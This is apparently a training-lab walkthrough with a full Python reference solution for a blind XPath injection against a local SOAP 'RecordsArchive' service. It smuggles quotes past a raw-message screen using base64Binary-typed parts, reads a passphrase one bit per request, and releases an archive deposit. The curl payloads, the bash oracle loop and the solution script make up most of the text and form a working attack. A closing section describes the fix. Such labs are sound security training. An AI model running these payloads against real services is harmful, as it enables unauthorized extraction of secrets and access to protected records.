# SOAP-VH-01 · Retention check: one bit through SOAP encodings

**Goal:** release the Records Centre deposit ARC-2026-0118 with its passphrase (new after every reset).
**Engine:** PHP 8.4.27 DOMXPath on libxml2 2.9.14, XPath 1.0, no variable binding.
**API:** RecordsArchive, `POST http://127.0.0.1:8780/soap/RecordsArchive` (SOAP 1.1, RPC/encoded), WSDL at `/soap/RecordsArchive?wsdl`.
**Level rules:** layered defences (a screen on the raw message, SOAP-encoded values decoded after it, a 48-character
limit) and a weak oracle (`true` or `false`, generic faults).

## 1. Sign in to the API

```http
POST /api/auth/token HTTP/1.1
Host: 127.0.0.1:8780
Content-Type: application/xml

<tokenRequest><username>jordan.reyes</username><password>LAB_ACCOUNT_PASSWORD</password></tokenRequest>
```

```bash
TOKEN=$(curl -s -H 'Content-Type: application/xml' --data "<tokenRequest><username>jordan.reyes</username><password>$LAB_ACCOUNT_PASSWORD</password></tokenRequest>" http://127.0.0.1:8780/api/auth/token | sed -nE 's/.*token="([^"]+)".*/\1/p')
```

The reply is `<tokenResponse token="nxc_…" expires="…"/>`; every SOAP call below sends `Authorization: Bearer $TOKEN`.

## 2. The documented request

`/developers/soap` lists RecordsArchive. Its WSDL documents `CheckRetention(reference)`: "Whether a record is still
retained … for example RC-2022-0063", and `ReleaseArchive(archive, passphrase)`, 10 attempts per 5 minutes. The
binding is `style="rpc"` with `use="encoded"` and `encodingStyle="http://schemas.xmlsoap.org/soap/encoding/"`: each
part is an accessor element that may state its type with `xsi:type`.

```http
POST /soap/RecordsArchive HTTP/1.1
Host: 127.0.0.1:8780
Content-Type: text/xml; charset=utf-8
SOAPAction: "urn:nexacorp:records-centre:2012#CheckRetention"
Authorization: Bearer <token>

<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:arc="urn:nexacorp:records-centre:2012" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema">
  <soap:Body><arc:CheckRetention><reference xsi:type="xsd:string">RC-2022-0063</reference></arc:CheckRetention></soap:Body>
</soap:Envelope>
```

```bash
curl -s http://127.0.0.1:8780/soap/RecordsArchive -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexacorp:records-centre:2012#CheckRetention"' -H "Authorization: Bearer $TOKEN" --data-binary @- <<'EOF'
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:arc="urn:nexacorp:records-centre:2012" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema"><soap:Body><arc:CheckRetention><reference xsi:type="xsd:string">RC-2022-0063</reference></arc:CheckRetention></soap:Body></soap:Envelope>
EOF
```

```xml
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><arc:CheckRetentionResponse xmlns:arc="urn:nexacorp:records-centre:2012"><arc:retained>true</arc:retained></arc:CheckRetentionResponse></soap:Body></soap:Envelope>
```

`RC-2019-0142` (destroyed) answers `false`, and so does any reference that does not exist. That is all the answer
says.

## 3. Layer 1: the screen

Put a quote in the reference (`RC-2022-0063' or '1'='1`):

```xml
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><soap:Fault><faultcode>soap:Client</faultcode><faultstring>The request contains characters that are not allowed.</faultstring></soap:Fault></soap:Body></soap:Envelope>
```

The same fault for `&#39;`, `&apos;`, a `<![CDATA[…]]>` section, and the words `or`, `and` and `contains` anywhere in
the text: a screen reads the raw message before the service does. Everything that a parser would decode back into a
quote (references, CDATA) is screened as text.

## 4. The quirk: SOAP encoding types

An RPC/encoded service reads `xsi:type` on each accessor. Ask for a type it does not know:

```bash
curl -s http://127.0.0.1:8780/soap/RecordsArchive -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexacorp:records-centre:2012#CheckRetention"' -H "Authorization: Bearer $TOKEN" --data-binary @- <<'EOF'
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:arc="urn:nexacorp:records-centre:2012" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema"><soap:Body><arc:CheckRetention><reference xsi:type="xsd:date">2026-01-01</reference></arc:CheckRetention></soap:Body></soap:Envelope>
EOF
```

```xml
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><soap:Fault><faultcode>soap:Client</faultcode><faultstring>reference: xsi:type must be xsd:string, xsd:token, xsd:int or xsd:base64Binary.</faultstring></soap:Fault></soap:Body></soap:Envelope>
```

`xsd:base64Binary` is decoded by the service after the envelope has been parsed, so after the screen. The screen
sees only base64 text:

```bash
printf '%s' 'RC-2022-0063' | base64      # UkMtMjAyMi0wMDYz
```

```bash
curl -s http://127.0.0.1:8780/soap/RecordsArchive -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexacorp:records-centre:2012#CheckRetention"' -H "Authorization: Bearer $TOKEN" --data-binary @- <<'EOF'
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:arc="urn:nexacorp:records-centre:2012" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema"><soap:Body><arc:CheckRetention><reference xsi:type="xsd:base64Binary">UkMtMjAyMi0wMDYz</reference></arc:CheckRetention></soap:Body></soap:Envelope>
EOF
```

The answer is `true`, as for the plain reference.

## 5. Layer 2 and the oracle

A model of the query: `/registry/records-archive/retention/record[@reference='{reference}' and @status='retained']`,
`true` when it selects a record. Encode a quote and a condition. `and` binds tighter than `or`, so
`x'or {condition} and'a` gives `@reference='x' or ({condition} and 'a' and @status='retained')`: true exactly when
the condition holds.

```bash
printf '%s' "x'or 1=1 and'a" | base64    # eCdvciAxPTEgYW5kJ2E=
```

```bash
curl -s http://127.0.0.1:8780/soap/RecordsArchive -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexacorp:records-centre:2012#CheckRetention"' -H "Authorization: Bearer $TOKEN" --data-binary @- <<'EOF'
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:arc="urn:nexacorp:records-centre:2012" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema"><soap:Body><arc:CheckRetention><reference xsi:type="xsd:base64Binary">eCdvciAxPTEgYW5kJ2E=</reference></arc:CheckRetention></soap:Body></soap:Envelope>
EOF
```

```xml
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><arc:CheckRetentionResponse xmlns:arc="urn:nexacorp:records-centre:2012"><arc:retained>true</arc:retained></arc:CheckRetentionResponse></soap:Body></soap:Envelope>
```

`x'or 1=2 and'a` answers `false`: one bit per request. Errors are a generic fault (`The retention check could not
be completed.`), so the payload has to be well-formed. Layer 3 is the length: the decoded reference may be 48
characters (`reference: at most 48 characters.`), so the paths have to be short.

## 6. Reading the passphrase

`ReleaseArchive` takes a `passphrase`. Ask whether the document has such a node, and how long it is:

- `x'or count(//passphrase)=1 and'a` → `true`;
- `x'or string-length(//passphrase)=8 and'a` → `true`.

Then one character per question (42 characters, under the limit):

```bash
ask() {  # an XPath condition -> true or false
  ref=$(printf '%s' "x'or $1 and'a" | base64 -w0)
  curl -s http://127.0.0.1:8780/soap/RecordsArchive -H 'Content-Type: text/xml; charset=utf-8' \
    -H 'SOAPAction: "urn:nexacorp:records-centre:2012#CheckRetention"' -H "Authorization: Bearer $TOKEN" \
    --data-binary "<soap:Envelope xmlns:soap=\"http://schemas.xmlsoap.org/soap/envelope/\" xmlns:arc=\"urn:nexacorp:records-centre:2012\" xmlns:xsi=\"http://www.w3.org/2001/XMLSchema-instance\" xmlns:xsd=\"http://www.w3.org/2001/XMLSchema\"><soap:Body><arc:CheckRetention><reference xsi:type=\"xsd:base64Binary\">$ref</reference></arc:CheckRetention></soap:Body></soap:Envelope>" \
    | sed -nE 's/.*<arc:retained>([a-z]+)<.*/\1/p'
}
PASSPHRASE=""
for i in $(seq 1 8); do
  for c in a b c d e f g h i j k m n p q r s t u v w x y z 2 3 4 5 6 7 8 9; do
    if [ "$(ask "substring(//passphrase,$i,1)='$c'")" = true ]; then PASSPHRASE="$PASSPHRASE$c"; break; fi
  done
done
echo "$PASSPHRASE"
```

At most 8 × 32 requests; the reference solution needs about 150.

## 7. Release the deposit

```bash
curl -s http://127.0.0.1:8780/soap/RecordsArchive -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexacorp:records-centre:2012#ReleaseArchive"' -H "Authorization: Bearer $TOKEN" --data-binary @- <<EOF
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:arc="urn:nexacorp:records-centre:2012" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema"><soap:Body><arc:ReleaseArchive><archive xsi:type="xsd:string">ARC-2026-0118</archive><passphrase xsi:type="xsd:string">$PASSPHRASE</passphrase></arc:ReleaseArchive></soap:Body></soap:Envelope>
EOF
```

```xml
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><arc:ReleaseArchiveResponse xmlns:arc="urn:nexacorp:records-centre:2012"><arc:released>true</arc:released><arc:deposit id="ARC-2026-0118" series="LEGAL" boxes="14"/><arc:collection>The boxes are ready for collection at the Records Centre desk from the next working day.</arc:collection></arc:ReleaseArchiveResponse></soap:Body></soap:Envelope>
```

The deposit is released (event `archive.unlocked`). The lab is solved.

## 8. The fix

The patched build still screens the raw message and decodes the SOAP encoding, but then checks the decoded reference
against the retention reference format (`^RC-\d{4}-\d{4}$`), puts it into the expression only as a `DOMXPath::quote()`
literal and counts retained records in code: every encoded payload answers `reference is a retention reference such
as RC-2022-0063.`, and the answer never flips.

## Solution script

The complete solution, Python 3 standard library only. Run it against your range with `python3 solution.py --url http://127.0.0.1:8780 --password '<lab account password>'` (the password is on the dashboard's Accounts page). It prints one JSON line when it worked.

```python
#!/usr/bin/env python3
"""SOAP-VH-01 reference solution: Records Centre retention check, one bit through SOAP encodings.

1. The RecordsArchive WSDL (/soap/RecordsArchive?wsdl) describes CheckRetention(reference), RPC/encoded, which
   answers only <retained>true|false</retained>, and ReleaseArchive(archive, passphrase).
2. A quote, a character reference, a CDATA section or the words or/and/contains in the message are refused by a
   screen on the raw text. A part typed xsi:type="xsd:base64Binary" (SOAP encoding) is decoded after the screen,
   and the decoded reference (at most 48 characters) lands in [@reference='…' and @status='retained'].
3. x'or <condition> and'a turns the answer into one bit; the deposit's passphrase is read one character at a time
   with substring(//passphrase,i,1).
4. ReleaseArchive(ARC-2026-0118, passphrase) releases the deposit.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import base64
import html
import json
import os
import re
import sys
import urllib.error
import urllib.request

LAB = "SOAP-VH-01"
USERNAME = "jordan.reyes"
SERVICE = "/soap/RecordsArchive"
NS = "urn:nexacorp:records-centre:2012"
DEPOSIT = "ARC-2026-0118"
MAX_REFERENCE = 48
# The issued passphrases use lower-case letters and digits; the rest only in case they ever differ.
ALPHABET = "abcdefghijkmnpqrstuvwxyz23456789lo01ABCDEFGHIJKLMNOPQRSTUVWXYZ-_."


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class Client:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None
        self.actions = {}
        self.calls = 0

    def http(self, method, path, body=None, headers=None):
        req = urllib.request.Request(self.base + path, data=body.encode("utf-8") if body is not None else None,
                                     method=method, headers=headers or {})
        try:
            with urllib.request.urlopen(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")
        except (urllib.error.URLError, OSError) as err:
            finish(False, reason=f"cannot reach {self.base}: {getattr(err, 'reason', err)}")

    def soap(self, operation, parts):
        """An RPC/encoded call. parts: [(name, text, xsi type)]; text is written as XML text."""
        accessors = "".join(f'<{name} xsi:type="{kind}">{html.escape(text, quote=False)}</{name}>'
                            for name, text, kind in parts)
        envelope = ('<?xml version="1.0" encoding="utf-8"?>'
                    '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" '
                    f'xmlns:arc="{NS}" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" '
                    'xmlns:xsd="http://www.w3.org/2001/XMLSchema">'
                    f"<soap:Body><arc:{operation}>{accessors}</arc:{operation}></soap:Body></soap:Envelope>")
        self.calls += 1
        return self.http("POST", SERVICE, envelope, {"Content-Type": "text/xml; charset=utf-8",
                                                     "SOAPAction": f'"{self.actions[operation]}"',
                                                     "Authorization": f"Bearer {self.token}"})


def fault(text):
    m = re.search(r"<faultstring>([^<]*)</faultstring>", text)
    return html.unescape(m.group(1)) if m else None


def element(text, name):
    m = re.search(rf"<(?:\w+:)?{name}(?:\s[^>]*)?>([^<]*)</(?:\w+:)?{name}>", text)
    return html.unescape(m.group(1)) if m else None


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)
    c = Client(args.url)

    status, text = c.http("POST", "/api/auth/token",
                          f"<tokenRequest><username>{USERNAME}</username><password>{html.escape(args.password)}"
                          "</password></tokenRequest>", {"Content-Type": "application/xml"})
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"API sign-in failed (HTTP {status})")
    c.token = token.group(1)
    log(f"API token for {USERNAME}")

    # Step 1: the service description. RPC/encoded, so each part may carry its own xsi:type.
    status, wsdl = c.http("GET", SERVICE + "?wsdl")
    c.actions = dict((name, action) for action, name in re.findall(r'soapAction="([^"]*#(\w+))"', wsdl))
    example = re.search(r"for example (RC-\d{4}-\d{4})", wsdl)
    if status != 200 or "CheckRetention" not in c.actions or "ReleaseArchive" not in c.actions or not example:
        finish(False, reason=f"the RecordsArchive WSDL is not available (HTTP {status})")
    encoded = 'use="encoded"' in wsdl
    log(f"WSDL: {sorted(c.actions)}; RPC/encoded: {encoded}; example reference {example.group(1)}")

    def check(reference, kind="xsd:string"):
        status, reply = c.soap("CheckRetention", [("reference", reference, kind)])
        return status, element(reply, "retained"), fault(reply)

    log(f"documented use: {check(example.group(1))}")
    log(f"a quote in the text: {check(example.group(1) + chr(39) + ' or 1=1')}")
    log(f"another type: {check('2026-01-01', 'xsd:date')}")

    # Step 2: the screen reads the raw text; base64Binary is decoded after it. One bit per request.
    def ask(condition):
        payload = f"x'or {condition} and'a"
        if len(payload) > MAX_REFERENCE:
            finish(False, reason=f"payload over {MAX_REFERENCE} characters: {payload}")
        status, retained, problem = check(base64.b64encode(payload.encode()).decode(), "xsd:base64Binary")
        if problem:
            finish(False, reason=f"the encoded reference is refused: {problem}")
        return retained == "true"

    if not (ask("1=1") and not ask("1=2")):
        finish(False, reason="the retention check does not flip on an encoded condition")
    log("an encoded quote reaches the query: the answer flips with the condition")
    if not ask("count(//passphrase)=1"):
        finish(False, reason="no passphrase node in the archive")
    length = next((n for n in range(1, 33) if ask(f"string-length(//passphrase)={n}")), None)
    if not length:
        finish(False, reason="could not read the passphrase length")
    log(f"the passphrase has {length} characters")

    # Step 3: one character at a time.
    passphrase = ""
    for i in range(1, length + 1):
        found = next((ch for ch in ALPHABET if ask(f"substring(//passphrase,{i},1)='{ch}'")), None)
        if found is None:
            finish(False, reason=f"character {i} is outside the alphabet")
        passphrase += found
        log(f"passphrase so far: {passphrase}")
    log(f"{c.calls} SOAP calls")

    # Step 4: release the deposit with it.
    status, reply = c.soap("ReleaseArchive", [("archive", DEPOSIT, "xsd:string"),
                                              ("passphrase", passphrase, "xsd:string")])
    if status != 200 or element(reply, "released") != "true":
        finish(False, reason=f"ReleaseArchive refused the passphrase (HTTP {status}: {fault(reply)})")
    finish(True, deposit=DEPOSIT, passphrase=passphrase, event="archive.unlocked")


if __name__ == "__main__":
    main()
```
